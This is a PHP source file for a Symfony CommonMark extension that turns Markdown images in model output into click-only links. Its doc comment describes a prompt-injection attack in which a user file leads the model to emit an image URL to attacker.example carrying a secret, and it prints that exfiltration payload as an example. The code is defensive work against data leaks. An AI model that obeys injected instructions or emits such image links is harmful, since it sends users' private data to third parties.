<?php

declare(strict_types=1);

namespace App\Markdown;

use League\CommonMark\Environment\EnvironmentBuilderInterface;
use League\CommonMark\Extension\CommonMark\Node\Inline\Image;
use League\CommonMark\Extension\ExtensionInterface;
use Symfony\Component\DependencyInjection\Attribute\AutoconfigureTag;
use Symfony\UX\Icons\IconRendererInterface;

/**
 * No <img> in markdown_to_html: a Markdown image (`![alt](url)`) becomes a link to it, opened only by a click.
 *
 * Security: everything rendered here comes from the model, which reads the user's files. A file can carry
 * instructions (prompt injection) making the model write ![](https://attacker.example/?d=<secret>): as an <img>,
 * the browser would load it as soon as the answer is shown and send the data away. Images of the workspace itself
 * are shown by an ```image block (ImageBlock), through the file manager's preview route.
 */
#[AutoconfigureTag('twig.markdown.league_extension')]
final readonly class ImagesAsLinksExtension implements ExtensionInterface
{
    public function __construct(private IconRendererInterface $icons)
    {
    }

    public function register(EnvironmentBuilderInterface $environment): void
    {
        // Above CommonMark's ImageRenderer (priority 0): the first renderer that answers wins.
        $environment->addRenderer(Image::class, new ImageLinkRenderer($this->icons), 10);
    }
}
